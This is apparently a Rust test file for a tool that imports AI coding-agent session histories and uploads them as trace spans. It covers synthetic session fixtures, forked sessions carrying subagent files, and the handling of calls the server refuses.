    if agent != Agent::Claude {
        lines.push(json!({"type": "session", "id": session, "cwd": "/work/demo"}));
    }
    for (n, id) in calls.iter().enumerate() {
        let timestamp = format!("2026-01-10T00:01:{:02}Z", n % 60);
        lines.push(if agent == Agent::Claude {
            json!({"type": "assistant", "sessionId": session, "uuid": id, "timestamp": timestamp,
                "message": {"id": format!("msg-{id}"), "role": "assistant", "model": "claude-sonnet-4-6",
                    "usage": {"input_tokens": 10, "output_tokens": 2},
                    "content": [{"type": "tool_use", "id": id, "name": "Bash", "input": {"command": "ls"}}]}})
        } else {
            json!({"type": "message", "id": id, "timestamp": timestamp,
                "message": {"role": "assistant", "model": "claude-sonnet-4-6",
                    "usage": {"input": 10, "output": 2},
                    "content": [{"type": "toolCall", "id": id, "name": "bash", "arguments": {"command": "ls"}}]}})
        });
    }
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
    fs::write(path, text).unwrap();
}

fn connected(server: &MockServer, home: &std::path::Path, key: &str, agent: Agent) {
    Connection::new(agent, &server.addr, key, None, WhenUnreachable::Allow)
        .unwrap()
        .save(home)
        .unwrap();
}

fn call_ids(spans: &[Value]) -> Vec<String> {
    let mut calls: Vec<_> = spans
        .iter()
        .filter(|span| span["name"] == "Tool observation")
        .map(|span| {
            let id = attribute(span, "gen_ai.tool.call.id");
            id.as_str().unwrap().to_owned()
        })
        .collect();
    calls.sort();
    calls
}

// Regression: an import stopped with nothing stored after a fork that had copied the
// files of its subagents. Their calls keep their trace IDs, but
// name the fork as the session that started them.
#[test]
fn a_fork_with_the_subagent_files_of_its_original_is_imported_in_full() {
    for agent in [Agent::Claude, Agent::Pi, Agent::Omp] {
        for wire_format in [OtlpWireFormat::Json, OtlpWireFormat::Protobuf] {
            let server = MockServer::start("copied-helpers", "allow");
            let home = tempfile::tempdir().unwrap();
            let home = home.path();
            connected(&server, home, "copied-helpers", agent);
            let project = match agent {
                Agent::Claude => ".claude/projects/demo",
                Agent::Pi => ".pi/agent/sessions/demo",
                _ => ".omp/agent/sessions/demo",
            };
            let project = home.join(project);
            for session in ["first", "second"] {
                let file = project.join(format!("{session}.jsonl"));
                write_calls(agent, &file, session, &[format!("{session}-call")]);
                let folder = match agent {
                    Agent::Omp => project.join(session),
                    _ => project.join(session).join("subagents"),
                };
                // Claude Code names the session that started the subagent in each record.
                let writer = if agent == Agent::Claude {
                    "first"
                } else {
                    "helper"
                };
                let calls = ["helper-1".to_owned(), "helper-2".to_owned()];
                write_calls(agent, &folder.join("agent-helper.jsonl"), writer, &calls);
            }
            let options = ImportOptions {
                window_days: None,
                wire_format,
                ..Default::default()
            };
            let report = import_history_with_options(home, agent, &options, None).unwrap();
            // Four files with six calls, each with a usage record.
            assert_eq!((report.sessions_found, report.spans_accepted), (4, 18));
            assert_eq!((report.spans_rejected, report.spans_in_conflict), (0, 0));
            let spans = uploaded_spans(&server);
            assert_eq!(
                call_ids(&spans),
                [
                    "first-call",
                    "helper-1",
                    "helper-1",
                    "helper-2",
                    "helper-2",
                    "second-call"
                ]
            );
            let traces: HashSet<_> = spans
                .iter()
                .filter(|span| span["name"] == "Tool observation")
                .map(|span| span["traceId"].to_string())
                .collect();
            assert_eq!(traces.len(), 4, "{agent:?}");
            let again = import_history_with_options(home, agent, &options, None).unwrap();
            assert_eq!((again.sessions_found, again.spans_submitted), (0, 0));
        }
    }
}

// Regression: one call that the server had from another person kept all others out.
#[cfg(unix)]
#[test]
fn a_refused_call_does_not_keep_the_rest_of_the_history_out() {
    let server = MockServer::start("one-refused", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    connected(&server, &home, "one-refused", Agent::Omp);
    let write = |file: usize, count: usize| {
        let calls: Vec<_> = (0..count).map(|n| format!("call-{file}-{n}")).collect();
        let path = home.join(format!(".omp/agent/sessions/demo/s{file}.jsonl"));
        write_calls(Agent::Omp, &path, &format!("s{file}"), &calls);
        calls
    };
    let all: Vec<_> = (0..4).flat_map(|file| write(file, 25)).collect();
    let run = |args: &[&str]| {
        isolated_command(support::gentrail_bin(), &home)
            .args(args)
            .args(["--agent", "omp", "--all", "--home"])
            .arg(&home)
            .output()
            .unwrap()
    };
    let refused = ["call-1-7".to_owned(), "call-2-24".to_owned()];
    server.refuse_calls(refused.clone());

    let first = run(&["history-import", "--json"]);
    assert_eq!(first.status.code(), Some(2), "{first:?}");
    let report: Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(report["spans_submitted"], 300);
    assert_eq!(report["spans_accepted"], 296);
    assert_eq!(report["spans_rejected"], 4);
    assert_eq!(report["spans_in_conflict"], 4);
    assert_eq!(report["sessions_in_conflict"], 2);
    assert!(report["batches_sent"].as_u64().unwrap() < 4);
    let mut stored = all.clone();
    stored.retain(|id| !refused.contains(id));
    stored.sort();
    assert_eq!(call_ids(&uploaded_spans(&server)), stored);

    // Only the files with a refused call are sent again, and it is said each time.
    for command in [&["history-import"][..], &["saas", "sync"]] {
        let again = run(command);
        assert_eq!(again.status.code(), Some(2), "{again:?}");
        let text = String::from_utf8_lossy(&again.stdout);
        assert!(
            text.contains("150 submitted, 146 accepted, 4 rejected"),
            "{text}"
        );
        assert!(
            text.contains("refused 4 span(s) from 2 session file(s) (omp)"),
            "{text}"
        );
        assert_eq!(call_ids(&uploaded_spans(&server)).len(), 48);
    }
    server.refuse_calls([]);
    let clean = run(&["history-import"]);
    assert!(clean.status.success(), "{clean:?}");
    assert!(!String::from_utf8_lossy(&clean.stdout).contains("refused"));
    server.take_otlp();

    // A history that belongs to another account stops, instead of asking for each call.
    let many = write(9, 300);
    server.refuse_calls(many);
    let stopped = run(&["history-import"]);
    assert!(!stopped.status.success(), "{stopped:?}");
    let error = String::from_utf8_lossy(&stopped.stderr);
    assert!(error.contains("The server refused 100 records"), "{error}");
    assert!(!error.contains("Retry"), "{error}");

    // Another 409 is about the whole request.
    server.refuse_calls([]);
    assert!(run(&["history-import"]).status.success());
    server.take_otlp();
    write(10, 2);
    let reset = "trace organization reset, retry";
    server.queue_trace_response("409 Conflict", &[], reset);
    let stopped = run(&["history-import"]);
    let error = String::from_utf8_lossy(&stopped.stderr);
    assert!(error.contains("rejected with HTTP 409"), "{error}");
    assert!(server.take_otlp().is_empty());
}
